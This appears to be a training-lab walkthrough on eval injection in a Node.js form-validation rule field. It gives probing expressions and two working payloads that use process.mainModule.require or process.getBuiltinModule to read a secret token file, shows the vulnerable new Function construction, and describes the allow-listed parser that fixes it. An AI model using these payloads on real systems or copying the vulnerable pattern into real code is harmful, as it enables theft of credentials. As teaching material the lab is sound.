# CI-02 · Intake form validation: the Function constructor

**Account:** `priya.raman` (operations) · **Where:** Workflows → Intake forms → a form (`/workflows/forms/1`) →
a field's **Validation rule** → **Test rule** · **Worker:** `rules-forms` (Node.js 22)

Every payload below was run against the worker's vulnerable and secure builds by
`services/worker-node/test/validation_rule.test.js`.

## 1. Use the feature normally

Open a field and look at its rule. Rules read like JavaScript expressions over `value` (the submitted
text) and `record` (the other fields of the form):

| Rule | Sample value | Result |
|---|---|---|
| `value.length === 22 && value.startsWith('GB')` | `GB29NWBK60161331926819` | `true` |
| `matches(value, 'EMAIL')` | `ap@kestrelridge.example` | `true` |
| `Number(value) > 0 && Number(value) <= 50000` | `75000` | `false` |
| `record.country !== 'GB' \|\| matches(value, 'POSTCODE_UK')` | `LS1 4AP` (country `GB`) | `true` |

The Test rule panel prints **Rule returned: …**, so the rule's return value is reflected to you.

## 2. Find out what evaluates the rule

| Rule | Result | What it tells you |
|---|---|---|
| `'nexa' + 'flow'` | `"nexaflow"` | Expressions are evaluated, not just compared. |
| `typeof process` | `"object"` | `process` exists: this is server-side **Node.js**, not a browser and not a template engine. |
| `typeof process.mainModule.require` | `"function"` | The program is CommonJS, and its `require` is one property away. |

Introduce a syntax error (`value.startsWith(`) and the panel shows the engine's own message,
`Rule error: Unexpected token ';'`. The `;` is not yours: it comes from the code wrapped around your rule
(`… return (<rule>);`), another sign that the text is compiled as JavaScript.

## 3. Read the node token

Use this as the validation rule (any sample value):

```js
process.mainModule.require('fs').readFileSync('/srv/worker/secrets/node-token','utf8')
```

The panel shows **Rule returned: "<32 hex characters>"**: the worker's node token. The Academy marks the
lab solved within a few seconds.

Node 22 also offers `process.getBuiltinModule`, which works without `mainModule`:

```js
process.getBuiltinModule('fs').readFileSync('/srv/worker/secrets/node-token','utf8')
```

## Why it works

`vulnerableTest()` builds the checker with

```js
new Function('value', 'record', 'matches', `"use strict"; return (${rule});`)
```

The rule text becomes the body of a real JavaScript function. Strict mode and the `return ( … )` wrapper
restrict nothing: a call into `process` is a perfectly valid expression. This is eval injection
(CWE-95), not template injection: there is no template, the input is pasted directly into code.

The evaluation runs in a short-lived executor process inside an isolated container (uid 10001, read-only
root, no network, 3-second budget), which is why you can read a file in the worker but nothing outside it.

## 4. Try it against the patched build

In the Academy, choose **Run against the patched build** and repeat the steps. The legitimate rules return
exactly the same results, but every payload above, `typeof process`, `value.constructor`, `this`,
`globalThis` and anything with `;`, `[`, backticks or `function` is refused with
**The rule is not valid: unsupported expression.**

The secure build parses the rule with a hand-written tokenizer and Pratt parser into a syntax tree of
allow-listed operations (`value`, `record.<field>`, literals, comparisons, `&& || !`, `+ -`, `.length`,
`startsWith endsWith includes toUpperCase toLowerCase trim`, `Number()`, `matches()`), then interprets the
tree over primitive values. No JavaScript is ever generated from the rule.
